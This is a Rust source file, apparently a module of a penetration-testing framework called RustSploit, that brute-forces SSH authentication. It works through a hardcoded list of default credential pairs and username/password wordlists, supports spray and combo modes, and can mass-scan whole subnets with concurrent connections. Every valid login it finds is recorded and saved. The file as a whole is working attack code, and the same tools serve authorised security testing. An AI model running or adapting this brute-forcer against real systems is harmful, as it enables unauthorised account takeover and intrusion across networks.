use anyhow::{Context, Result, anyhow};
use colored::*;
use ssh2::Session;
use std::{
    io::Write,
    net::{IpAddr, ToSocketAddrs},
    time::Duration,
};
use tokio::{task::spawn_blocking, time::timeout};

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::utils::wordlist;
use crate::utils::{
    BruteforceConfig, LoginResult, SubnetScanConfig, generate_combos_mode, is_subnet_target,
    load_credential_file, parse_combo_mode, run_bruteforce, run_subnet_bruteforce,
};
use crate::utils::{
    cfg_prompt_default, cfg_prompt_existing_file, cfg_prompt_output_file, cfg_prompt_port,
    cfg_prompt_yes_no, get_filename_in_current_dir, load_lines, normalize_target,
};

// Constants
const DEFAULT_SSH_PORT: u16 = 22;
const DEFAULT_CREDENTIALS: &[(&str, &str)] = &[
    ("root", "root"),
    ("admin", "admin"),
    ("user", "user"),
    ("guest", "guest"),
    ("root", "123456"),
    ("admin", "123456"),
    ("root", "password"),
    ("admin", "password"),
    ("root", ""),
    ("admin", ""),
    ("ubuntu", "ubuntu"),
    ("test", "test"),
    ("oracle", "oracle"),
];

pub fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "SSH Brute Force".to_string(),
        description: "Brute-force SSH authentication using username/password wordlists. Supports default credential testing, combo mode, concurrent connections, and subnet/mass scanning.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(22),
    }
}

pub async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("ssh_bruteforce requires a single-host target")?;
    crate::mprintln!("{}", "=== SSH Brute Force Module ===".bold());
    crate::mprintln!("[*] Target: {}", target);

    // --- Subnet Scan Mode ---
    if is_subnet_target(target) {
        let port: u16 = cfg_prompt_port("port", "SSH Port", DEFAULT_SSH_PORT).await?;

        let usernames_file =
            cfg_prompt_existing_file("username_wordlist", "Username wordlist").await?;
        let passwords_file =
            cfg_prompt_existing_file("password_wordlist", "Password wordlist").await?;
        let users = if wordlist::should_stream(&usernames_file) {
            let mut lines = Vec::new();
            let mut reader = wordlist::BatchedReader::open(&usernames_file).await?;
            while let Some(batch) = reader.next_batch().await? {
                lines.extend(batch);
            }
            lines
        } else {
            load_lines(&usernames_file)?
        };
        let passes = if wordlist::should_stream(&passwords_file) {
            let mut lines = Vec::new();
            let mut reader = wordlist::BatchedReader::open(&passwords_file).await?;
            while let Some(batch) = reader.next_batch().await? {
                lines.extend(batch);
            }
            lines
        } else {
            load_lines(&passwords_file)?
        };
        if users.is_empty() {
            return Err(anyhow!("User list empty"));
        }
        if passes.is_empty() {
            return Err(anyhow!("Pass list empty"));
        }

        let concurrency: usize = {
            let input = cfg_prompt_default("concurrency", "Max concurrent hosts", "10").await?;
            input.parse::<usize>().unwrap_or(10).clamp(1, 256)
        };
        let verbose = cfg_prompt_yes_no("verbose", "Verbose mode?", false).await?;
        let output_file = cfg_prompt_output_file(
            "output_file",
            "Output result file",
            "ssh_subnet_results.txt",
        )
        .await?;

        let connection_timeout: u64 = {
            let input = cfg_prompt_default("timeout", "Connection timeout (seconds)", "5").await?;
            input.parse::<u64>().unwrap_or(5).clamp(1, 60)
        };
        let timeout_duration = Duration::from_secs(connection_timeout);

        let limiter = ctx.limiter.clone();
        let module_path = ctx.module_path.clone();
        let hits = run_subnet_bruteforce(
            target,
            port,
            users,
            passes,
            &SubnetScanConfig {
                concurrency,
                verbose,
                output_file,
                service_name: "ssh",
                jitter_ms: 50,
                source_module: "creds/generic/ssh_bruteforce",
                skip_tcp_check: false,
                state_file: None,
            },
            move |ip: IpAddr, port: u16, user: String, pass: String| {
                let timeout_dur = timeout_duration;
                let limiter = limiter.clone();
                let module_path = module_path.clone();
                async move {
                    let host = ip.to_string();
                    limiter.acquire(&module_path, &host).await;
                    let addr = format!("{}:{}", ip, port);
                    match try_ssh_login(&addr, &user, &pass, timeout_dur).await {
                        Ok(true) => LoginResult::Success,
                        Ok(false) => LoginResult::AuthFailed,
                        Err(e) => LoginResult::Error {
                            message: e.to_string(),
                            retryable: true,
                        },
                    }
                }
            },
        )
        .await?;
        let mut outcome = ModuleOutcome::ok();
        for (host, user, pass) in &hits {
            outcome.findings.push(Finding {
                target: host.clone(),
                kind: FindingKind::Credential,
                message: format!("Valid SSH credentials found: {}:{}", user, pass),
                data: Some(serde_json::json!({
                    "username": user,
                    "password": pass,
                    "service": "ssh",
                    "port": port,
                })),
            });
        }
        return Ok(outcome);
    }

    // --- Single Target Mode ---
    let port: u16 = cfg_prompt_port("port", "SSH Port", DEFAULT_SSH_PORT).await?;

    // Ask about default credentials
    let use_defaults =
        cfg_prompt_yes_no("use_defaults", "Try default credentials first?", true).await?;

    let usernames_file =
        if cfg_prompt_yes_no("use_username_wordlist", "Use username wordlist?", true).await? {
            Some(cfg_prompt_existing_file("username_wordlist", "Username wordlist").await?)
        } else {
            None
        };

    let builtin_lists = wordlist::catalogue();
    if !builtin_lists.is_empty() {
        crate::mprintln!(
            "{}",
            format!(
                "[*] Built-in wordlists available: {}",
                builtin_lists.join(", ")
            )
            .dimmed()
        );
    }

    let passwords_file =
        if cfg_prompt_yes_no("use_password_wordlist", "Use password wordlist?", true).await? {
            let file_input =
                cfg_prompt_existing_file("password_wordlist", "Password wordlist").await?;
            // If input matches a built-in wordlist name, resolve it to a local path
            if !std::path::Path::new(&file_input).exists() {
                if let Ok(resolved) = wordlist::resolve(&file_input).await {
                    crate::mprintln!(
                        "{}",
                        format!("[*] Resolved built-in wordlist to: {}", resolved.display())
                            .green()
                    );
                    Some(resolved.to_string_lossy().to_string())
                } else {
                    Some(file_input)
                }
            } else {
                Some(file_input)
            }
        } else {
            None
        };

    if !use_defaults && usernames_file.is_none() && passwords_file.is_none() {
        return Err(anyhow!(
            "At least one wordlist or default credentials must be enabled"
        ));
    }

    let concurrency: usize = {
        let input = cfg_prompt_default("concurrency", "Max concurrent tasks", "10").await?;
        input.parse::<usize>().unwrap_or(10).clamp(1, 256)
    };

    let connection_timeout: u64 = {
        let input = cfg_prompt_default("timeout", "Connection timeout (seconds)", "5").await?;
        input.parse::<u64>().unwrap_or(5).clamp(1, 60)
    };

    let retry_on_error =
        cfg_prompt_yes_no("retry_on_error", "Retry on connection errors?", true).await?;
    let max_retries: usize = if retry_on_error {
        let input = cfg_prompt_default("max_retries", "Max retries per attempt", "2").await?;
        input.parse::<usize>().unwrap_or(2).clamp(1, 10)
    } else {
        0
    };

    let stop_on_success =
        cfg_prompt_yes_no("stop_on_success", "Stop on first success?", true).await?;
    let save_results = cfg_prompt_yes_no("save_results", "Save results to file?", true).await?;
    let save_path = if save_results {
        let default_name = format!(
            "ssh_brute_results_{}.txt",
            target.replace(['/', ':', '.', '[', ']', '\\'], "_")
        );
        Some(cfg_prompt_output_file("output_file", "Output file", &default_name).await?)
    } else {
        None
    };
    let verbose = cfg_prompt_yes_no("verbose", "Verbose mode?", false).await?;
    let combo_input =
        cfg_prompt_default("combo_mode", "Combo mode (linear/combo/spray)", "combo").await?;

    let connect_addr = normalize_target(&crate::utils::network::format_host_port(target, port)).unwrap_or_else(|e| {
        tracing::debug!("normalize_target failed: {e}");
        crate::utils::network::format_host_port(target, port)
    });

    crate::mprintln!(
        "\n{}",
        format!("[*] Starting brute-force on {}", connect_addr).cyan()
    );

    // Load wordlists — use streaming reader for large files to avoid OOM
    let mut usernames = Vec::new();
    if let Some(ref file) = usernames_file {
        if wordlist::should_stream(file) {
            wordlist::for_each_batch(file, wordlist::DEFAULT_BATCH_SIZE, |batch| {
                usernames.extend(batch);
                async { Ok(()) }
            })
            .await?;
        } else {
            usernames = load_lines(file)?;
        }
        if usernames.is_empty() {
            crate::mprintln!("{}", "[!] Username wordlist is empty.".yellow());
        } else {
            crate::mprintln!(
                "{}",
                format!("[*] Loaded {} usernames", usernames.len()).green()
            );
        }
    }

    let mut passwords = Vec::new();
    if let Some(ref file) = passwords_file {
        if wordlist::should_stream(file) {
            wordlist::for_each_batch(file, wordlist::DEFAULT_BATCH_SIZE, |batch| {
                passwords.extend(batch);
                async { Ok(()) }
            })
            .await?;
        } else {
            passwords = load_lines(file)?;
        }
        if passwords.is_empty() {
            crate::mprintln!("{}", "[!] Password wordlist is empty.".yellow());
        } else {
            crate::mprintln!(
                "{}",
                format!("[*] Loaded {} passwords", passwords.len()).green()
            );
        }
    }

    // Default credentials are PAIRS. Appending each side to its own list and then
    // running the cross-product would try every user with every default
    // password (~7× more attempts, multiplied lockout risk) instead of the
    // intended pairs. Keep them as explicit combos.
    let mut default_combos: Vec<(String, String)> = Vec::new();
    if use_defaults {
        for (user, pass) in DEFAULT_CREDENTIALS {
            default_combos.push((user.to_string(), pass.to_string()));
        }
        crate::mprintln!(
            "{}",
            format!(
                "[*] Added {} default credential pair(s)",
                DEFAULT_CREDENTIALS.len()
            )
            .green()
        );
    }

    // Wordlists may legitimately be empty when built-in default pairs are
    // enabled — the run is only impossible when NOTHING is left to try.
    if usernames.is_empty() && passwords.is_empty() && default_combos.is_empty() {
        return Err(anyhow!(
            "No usernames or passwords available (supply a wordlist or enable default credentials)"
        ));
    }

    // Defaults first (they are pairs, not list inputs), then the wordlist cross
    // product, then any operator credential-file pairs.
    let mut combos = default_combos;
    combos.extend(generate_combos_mode(
        &usernames,
        &passwords,
        parse_combo_mode(&combo_input),
    ));
    if cfg_prompt_yes_no(
        "cred_file",
        "Load additional user:pass combos from file?",
        false,
    )
    .await?
    {
        let cred_path =
            cfg_prompt_existing_file("cred_file_path", "Credential file (user:pass per line)")
                .await?;
        combos.extend(load_credential_file(&cred_path)?);
    }
    let timeout_duration = Duration::from_secs(connection_timeout);

    let limiter = ctx.limiter.clone();
    let module_path = ctx.module_path.clone();
    let try_login = move |t: String, p: u16, user: String, pass: String| {
        let timeout_dur = timeout_duration;
        let limiter = limiter.clone();
        let module_path = module_path.clone();
        async move {
            limiter.acquire(&module_path, &t).await;
            let addr = normalize_target(&format!("{}:{}", t, p)).unwrap_or_else(|e| {
                tracing::debug!("normalize_target failed: {e}");
                format!("{}:{}", t, p)
            });
            match try_ssh_login(&addr, &user, &pass, timeout_dur).await {
                Ok(true) => LoginResult::Success,
                Ok(false) => LoginResult::AuthFailed,
                Err(e) => LoginResult::Error {
                    message: e.to_string(),
                    retryable: true,
                },
            }
        }
    };

    let result = run_bruteforce(
        &BruteforceConfig {
            target: target.to_string(),
            port,
            concurrency,
            stop_on_success,
            verbose,
            delay_ms: 0,
            max_retries,
            service_name: "ssh",
            jitter_ms: 50,
            source_module: "creds/generic/ssh_bruteforce",
        },
        combos,
        try_login,
    )
    .await?;

    result.print_found();
    if let Some(ref path) = save_path {
        result.save_to_file(path)?;
    }

    // Unknown / errored attempts
    if !result.errors.is_empty() {
        crate::mprintln!(
            "{}",
            format!(
                "[?] Collected {} unknown/errored SSH responses.",
                result.errors.len()
            )
            .yellow()
            .bold()
        );
        if cfg_prompt_yes_no(
            "save_unknown_responses",
            "Save unknown responses to file?",
            true,
        )
        .await?
        {
            let default_name = "ssh_unknown_responses.txt";
            let fname = cfg_prompt_output_file(
                "unknown_responses_file",
                "What should the unknown results be saved as?",
                default_name,
            )
            .await?;
            let filename = get_filename_in_current_dir(&fname);
            use std::os::unix::fs::OpenOptionsExt;
            let mut opts = std::fs::OpenOptions::new();
            opts.write(true).create(true).truncate(true);
            opts.mode(0o600);
            match opts.open(&filename) {
                Ok(mut file) => {
                    writeln!(
                        file,
                        "# SSH Bruteforce Unknown/Errored Responses (host,user,pass,error)"
                    )?;
                    for (host, user, pass, msg) in &result.errors {
                        writeln!(file, "{} -> {}:{} - {}", host, user, pass, msg)?;
                    }
                    file.flush()?;
                    crate::mprintln!(
                        "{}",
                        format!("[+] Unknown responses saved to '{}'", filename.display()).green()
                    );
                }
                Err(e) => {
                    crate::mprintln!(
                        "{}",
                        format!(
                            "[!] Could not create unknown response file '{}': {}",
                            filename.display(),
                            e
                        )
                        .red()
                    );
                }
            }
        }
    }

    let mut outcome = ModuleOutcome::ok();
    for (host, user, pass) in &result.found {
        outcome.findings.push(Finding {
            target: host.clone(),
            kind: FindingKind::Credential,
            message: format!("Valid SSH credentials found: {}:{}", user, pass),
            data: Some(serde_json::json!({
                "username": user,
                "password": pass,
                "service": "ssh",
                "port": port,
            })),
        });
    }
    Ok(outcome)
}

async fn try_ssh_login(
    normalized_addr: &str,
    user: &str,
    pass: &str,
    timeout_duration: Duration,
) -> Result<bool> {
    let user_owned = user.to_string();
    let pass_owned = pass.to_string();
    let addr_owned = normalized_addr.to_string();

    let handle = spawn_blocking(move || {
        let socket_addr: std::net::SocketAddr = addr_owned
            .parse()
            .or_else(|e| {
                tracing::debug!("SSH addr parse failed ({e:#}), falling back to DNS");
                addr_owned.to_socket_addrs().and_then(|mut a| {
                    a.next().ok_or_else(|| {
                        std::io::Error::new(std::io::ErrorKind::NotFound, "No addresses resolved")
                    })
                })
            })
            .with_context(|| format!("Cannot resolve address {}", addr_owned))?;
        let tcp = crate::utils::blocking_tcp_connect(&socket_addr, timeout_duration)
            .context("Connection error")?;
        tcp.set_read_timeout(Some(timeout_duration))?;
        tcp.set_write_timeout(Some(timeout_duration))?;

        let mut sess = Session::new().context("Failed to create SSH session")?;
        sess.set_timeout(timeout_duration.as_millis() as u32);
        sess.set_tcp_stream(tcp);

        sess.handshake().context("SSH handshake failed")?;

        // A rejected password is a *definitive* failed login, not a
        // retryable transport error. ssh2 returns Err when authentication
        // is refused, so propagating it with `?` (as before) made every
        // wrong password look like a connection error: it triggered
        // retries/backoff, inflated the error stats, and falsely tripped
        // lockout detection. Mirror ssh_spray::try_ssh_auth and report the
        // rejection as Ok(false) so the engine records a clean AuthFailed.
        let authed = match sess.userauth_password(&user_owned, &pass_owned) {
            Ok(_) => sess.authenticated(),
            Err(e) => {
                // Only a genuine auth REJECTION is a definitive Ok(false).
                // Transport/method errors (socket recv/send, timeout, KEX,
                // "method not supported") must propagate so the engine retries
                // instead of recording a possibly-valid password as "wrong".
                if is_ssh_auth_rejection(&e) {
                    tracing::trace!("SSH auth rejected: {e}");
                    false
                } else {
                    if let Err(d) = sess.disconnect(None, "", None) {
                        tracing::trace!("SSH disconnect: {d}");
                    }
                    return Err(anyhow!("SSH auth transport error: {e}"));
                }
            }
        };

        if let Err(e) = sess.disconnect(None, "", None) {
            tracing::trace!("SSH disconnect: {e}");
        }
        Ok(authed)
    });

    let join_result = timeout(timeout_duration + Duration::from_secs(2), handle)
        .await
        .map_err(|e| anyhow!("Connection timeout: {e}"))?;

    join_result.context("Join error")?
}

/// True only for a genuine SSH authentication rejection (a wrong password),
/// which is a definitive negative. libssh2 surfaces this as
/// LIBSSH2_ERROR_AUTHENTICATION_FAILED (-18) or PUBLICKEY_UNVERIFIED (-19);
/// every other code (socket recv/send -7/-43, timeout -30, disconnect -13,
/// method-not-supported -12, KEX failures, …) is a transport/negotiation fault
/// that should be retried, not recorded as a wrong credential.
fn is_ssh_auth_rejection(e: &ssh2::Error) -> bool {
    matches!(
        e.code(),
        ssh2::ErrorCode::Session(-18) | ssh2::ErrorCode::Session(-19)
    )
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn ssh_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/ssh_bruteforce",
    native,
    pre_check = ssh_bruteforce_pre_check
);
